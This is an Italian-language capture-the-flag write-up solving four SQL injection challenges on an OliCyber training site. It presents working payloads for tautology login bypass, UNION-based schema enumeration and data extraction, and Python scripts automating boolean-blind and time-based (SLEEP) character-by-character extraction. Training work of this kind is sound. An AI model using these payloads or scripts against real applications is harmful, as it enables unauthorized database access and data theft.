# SQL Injection

## Logic

Seguire le istruzioni al sito http://web-17.challs.olicyber.it/logic. Realizzare una query per estrarre la flag dal database. 

La query viene eseguita inserendo l'input dell'utente dentro due apici ```'...'```:
```sql
SELECT * FROM login WHERE password = '*il tuo input*'
```

Si inserisce una condizione sempre verificata, sfruttando il fatto che l'input non è sanificato: ```' OR '1'='1```. Questo diventa:
```sql
SELECT * FROM login WHERE password = '' OR '1'='1'
```
Ottenendo la flag. 

## Union

Seguire le istruzioni al sito http://web-17.challs.olicyber.it/union. Realizzare una query per estrarre la flag dal database. 
La query eseguita è la seguente:
```sql
SELECT * FROM dummy_data WHERE id='*il tuo input*'
```

Per determinare il numero di colonne della query si utilizza come input ```1' OR 1=1 UNION SELECT 1,2,3,4,5,6 -- ```:
```sql
SELECT * FROM dummy_data WHERE id='1' OR 1=1 UNION SELECT 1,2,3,4,5,6 -- ' 
```
La tabella di partenza della query quindi contiene 6 colonne. Alternativamente si potrebbe utilizzare ```ORDER BY``` ed arrivare alla stessa soluzione, ```1' ORDER BY 6 -- ```:
```sql
SELECT * FROM dummy_data WHERE id='1' ORDER BY 6 -- '
```

Provando ad accedere allo ```schemata```, esce un errore dovuto al numero di colonne diverso, ```1' UNION SELECT schema_name FROM information_schema.schemata -- ```, per cui si inseriscono altre 5 colonne di di buffer, ```1' UNION SELECT schema_name,1,2,3,4,5 FROM information_schema.schemata -- ```. 
Inoltre per visualizzare solamente il risultato della query inserite si inserisce una condizione falsa prima dell'union ```1' AND 1=0 UNION SELECT schema_name,1,2,3,4,5 FROM information_schema.schemata -- ```, oppure semplicemente si omette il valore da assegnare ad ```id```:
```sql
SELECT * FROM dummy_data WHERE id='' UNION SELECT schema_name,1,2,3,4,5 FROM information_schema.schemata -- '
```
Poi si effettua lo stesso processo per determinare la tabella da considerare:
```sql
SELECT * FROM dummy_data WHERE id='' UNION SELECT table_name,1,2,3,4,5 FROM information_schema.tables -- '
```
Analizzando l'output, si sceglie di accedere alla tabella chiamata  ```real_data```, e visualizzare le sue colonne:
```sql
SELECT * FROM dummy_data WHERE id='' UNION SELECT column_name,2,3,4,5,6 FROM information_schema.columns WHERE table_name='real_data' -- '
```

A questo punto si può accedere direttamente alla colonna di interesse ```flag``` nella tabella ```real_data```:
```sql
SELECT * FROM dummy_data WHERE id='' UNION SELECT flag,2,3,4,5,6 FROM real_data -- '
```

## Blind

Seguire le istruzioni al sito http://web-17.challs.olicyber.it/blind. Realizzare una query per estrarre la flag dal database. 

Sul sito è presente uno snippet di pseudocodice per automatizzare questo attacco, cercando iterativamente su vari caratteri per determinare il valore valido:
```
index = 0
result = ''
for index < len(SECRET):
    for every character x in dictionary:
        if SECRET[index] == x:
            result[index] = x
            break
    
    index++
```
Per ```SECRET``` si intende il valore contenuto nel database, quindi bisogna sostituire le condizioni contenti questa variabile con interazioni con il server. Bisogna inoltre definire un alfabeto contente tutti i possibili caratteri che ci si aspetta siano presenti in ```dictionary```. Dalla libreria ```strings``` si possono includere tutti i caratteri ASCII. 

Invece di usare ```SECRET[index]```, si definisce una funzione ```check_char```, che controlla se un certo carattere appartiene alla flag. Questa aggiunge il carattere ad una sequenza nota, corretta, ed invia la richiesta al server. 
Bisogna quindi determinare come inviare una richiesta, specificando una query da eseguire. 
Per farlo bisogna determinare dov'è contenuta la flag:
```sql
SELECT * FROM main WHERE id='1' AND (SELECT 1 FROM information_schema.tables WHERE table_name='secret')='1'

SELECT * FROM main WHERE id='1' AND (SELECT 1 FROM information_schema.columns WHERE column_name='asecret')='1'
```
Si può andare a tentativi utilizzando parole chiave o utilizzando lo stesso script automatizzato per cercare il nome di questi campi. Si trova che la flag è contenuta nella colonna ```asecret``` della tabella ```secret```. 

La query è quindi formata da:
```sql
SELECT * FROM main WHERE id='1' AND (SELECT 1 FROM secret WHERE asecret LIKE '%')='1'
```
Dove al posto di ```%```, si inserisce la sequenza di caratteri da testare, poiché non è noto l'alfabeto si converte in esadecimale e si considerano solo i caratteri esadecimali ```0123456789abcedf```:
```sql
SELECT * FROM main WHERE id='1' AND (SELECT 1 FROM secret WHERE HEX(asecret) LIKE '%')='1'
```
Per definire la richiesta si può utilizzare la classe ```Inj``` fornita, oppure seguire i dettagli della classe per realizzare il singolo modulo ```check_char```:
```py
def check_char(char, result):
    json_token = SESS.get(URL+'get_token').json()
    headers = { "X-CSRFToken" : json_token['token'] }
    
    query = f"1' AND (SELECT 1 FROM secret WHERE HEX(asecret) LIKE '{result+char}%') = '1"
    data = { "query" : query }

    r = SESS.post(URL+'blind', json=data, headers=headers).json()
    return r['result'] == 'Success'
```

Si crea un loop infinito, ed ad ogni iterazione si passa  il risultato ed il carattere successivo alla lista alla funzione ```check_char```, aggiungendo il carattere al risultato se la risposta è positiva, e continuando se è negativa. 
Se si itera su tutti i caratteri senza avere una risposta positiva, allora si è superata la lunghezza della stringa da individuare e bisogna terminare l'esecuzione:
```py
def find_solution():
    result = ''
    while(True):
        for char in DICTIONARY:
            if check_char(char, result):
                result += char
                break
        else:
            break
    
    result = codecs.decode(result, "hex").decode("utf-8")
    print(result)
```

## Time 

Seguire le istruzioni al sito http://web-17.challs.olicyber.it/time. Realizzare una query per estrarre la flag dal database. 

Viene fornita sia la tabella ```flags``` che la colonna ```flag``` dov'è contenuta la flag. 

Le query non producono più un output, quindi bisogna usare la funzione ```SLEEP()``` di SQL per modificare la query precedente, per ritardare la risposta in caso di risultato positivo. Misurando la media del tempo di richiesta, queste arrivano in ~100ms, per cui si sceglie un tempo di attesa di 300ms, per evitare aumenti imprevisti della latenza:
```sql
SELECT * FROM main WHERE id='1' AND (SELECT SLEEP(0.3) FROM secret WHERE HEX(asecret) LIKE '%')='1'
```

Inoltre bisogna modificare la condizione per la funzione ```check_char```, per verificare il tempo impiegato dalla richiesta:
```py
def check_char(char, result):
    json_token = SESS.get(URL+'get_token').json()
    headers = { "X-CSRFToken" : json_token['token'] }
    
    query = f"1' AND (SELECT SLEEP(0.3) FROM flags WHERE HEX(flag) LIKE '{result+char}%') = '1"
    data = { "query" : query }

    start = time()
    r = SESS.post(URL+'time', json=data, headers=headers).json()
    return time() - start > 0.3
```
Dopo averla aggiornata, la soluzione si trova chiamando ```find_solution()```. 